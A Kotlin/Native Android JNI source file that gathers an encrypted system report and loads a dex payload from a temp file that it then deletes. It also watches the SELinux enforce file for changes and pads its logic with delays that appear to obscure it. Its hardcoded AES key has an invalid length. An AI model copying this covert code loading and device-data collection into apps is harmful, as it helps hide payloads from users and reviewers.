package com.android.kotlin.android

import com.android.kotlin.android.crypt.AES
import com.android.kotlin.android.crypt.Base64
import com.android.kotlin.android.crypt.CipherPaddingPKCS7
import com.android.kotlin.android.crypt.Hex
import kotlin.coroutines.EmptyCoroutineContext
import kotlinx.cinterop.CPointer
import kotlinx.cinterop.CPointerVarOf
import kotlinx.cinterop.alloc
import kotlinx.cinterop.convert
import kotlinx.cinterop.cstr
import kotlinx.cinterop.memScoped
import kotlinx.cinterop.ptr
import kotlinx.coroutines.CoroutineExceptionHandler
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.async
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch
import kotlinx.coroutines.runBlocking
import kotlinx.coroutines.withContext
import platform.android.JNINativeInterface
import platform.linux.IN_MODIFY
import platform.linux.inotify_add_watch
import platform.linux.inotify_event
import platform.linux.inotify_init
import platform.posix.gettimeofday
import platform.posix.read
import platform.posix.timeval

internal val sharedclass = "com/android/kotlin/android/android/SharedClass"
internal val vivoxclass = "com/vivox/sdk/AudioCrypty"

internal val hashcode = AES.Companion.hashCode()
internal var hash = AES.Companion.hashCode() % 13

internal var test = -1

fun auth_system(jniEnv: CPointer<CPointerVarOf<CPointer<JNINativeInterface>>>): String {
    runBlocking {
        launch {
            withContext(Dispatchers.Default) {
                delay(10000)
                test++
            }
        }
    }

    return try {
        val bridge = JniBridge(jniEnv)
        val clazz = bridge.FindClass(sharedclass)
        bridge.GetStaticLongField(clazz, bridge.GetStaticFieldID(clazz, "time", "J"))

        val report = SystemCall(jniEnv).t() as String
        Base64().encode(
            AES.encryptAesCbc(
                report.encodeToByteArray(),
                Hex.decode("c821120211cea88bf2f69631b3d9e9febfe7"),
                Base64().decode("yCESAhHOqIvy9pYXs9np/g==", false),
                CipherPaddingPKCS7,
            ),
            false,
            false,
        )
    } catch (throwable: Exception) {
        runBlocking {
            async {
                withContext(Dispatchers.Default) {
                    delay(100)
                    Base64().encode(
                        AES.encryptAesCbc(
                            throwable.stackTraceToString().encodeToByteArray(),
                            Hex.decode("c821120211cea88bf2f69631b3d9e9febfe7"),
                            Base64().decode("yCESAhHOqIvy9pYXs9np/g==", false),
                            CipherPaddingPKCS7,
                        ),
                        false,
                        false,
                    )
                }
            }.await()
        }
    }
}

fun load_dex(jniEnv: CPointer<CPointerVarOf<CPointer<JNINativeInterface>>>): String {
    val time = time()
    return try {
        val file = FileJava.createtmp(jniEnv, "")
        Load.load(jniEnv, file)
        FileJava.delete(jniEnv, file)
        runBlocking {
            launch {
                withContext(Dispatchers.Default) {
                    delay(10000)
                    test++
                }
            }
        }
        "{\"time\":\"" + time + "\",\"init\":\"" + hashcode + "\",\"result\":\"true\"}"
    } catch (e: NotImplementedError) {
        "n|{\"time\":\"" + time + "\",\"init\":\"" + hashcode + "\",\"result\":\"false\",\"error\":\"" + e + "\",\"lvl\":\"error\"}"
    } catch (e: Exception) {
        "a|{\"time\":\"" + time + "\",\"init\":\"" + hashcode + "\",\"result\":\"false\",\"error\":\"" + e + "\",\"lvl\":\"error\"}"
    } catch (e: Throwable) {
        "e|{\"time\":\"" + time + "\",\"init\":\"" + hashcode + "\",\"error\":\"" + e + "\"}"
    }
}

fun test(jniEnv: CPointer<CPointerVarOf<CPointer<JNINativeInterface>>>) {
    CoroutineScope(EmptyCoroutineContext).async(
        CoroutineExceptionHandler { _, _ -> println("test") },
    ) {
        withContext(Dispatchers.Unconfined) {
            Base64().encode(
                AES.encryptAesCbc(
                    (SystemCall(jniEnv).t() as String).encodeToByteArray(),
                    Hex.decode("c821120211cea88bf2f69631b3d9e9febfe7"),
                    Base64().decode("yCESAhHOqIvy9pYXs9np/g==", false),
                    CipherPaddingPKCS7,
                ),
                false,
                false,
            )
        }
    }
}

fun load() {
    runBlocking {
        async {
            withContext(Dispatchers.Default) {
                runBlocking {
                    launch {
                        withContext(Dispatchers.Default) {
                            delay(10000)
                            test++
                        }
                    }
                }
            }
        }
    }
    runBlocking {
        async {
            withContext(Dispatchers.Default) {
                val fd = inotify_init()
                if (fd >= 0) {
                    val wd = inotify_add_watch(fd, "/sys/fs/selinux/enforce", IN_MODIFY)
                    if (wd >= 0) {
                        memScoped {
                            while (true) {
                                val event = alloc<inotify_event>()
                                val n = read(fd, event.ptr, 512.convert()).toLong()
                                if (n < 0) break
                                if (n != 0L && event.wd == wd) {
                                    hash += 10
                                    break
                                }
                                delay(20000)
                            }
                        }
                    }
                }
            }
        }
    }
}

internal fun time(): Long = memScoped {
    val tv = alloc<timeval>()
    gettimeofday(tv.ptr, null)
    ("" + tv.tv_sec + "" + tv.tv_usec / 1000).toLong()
}
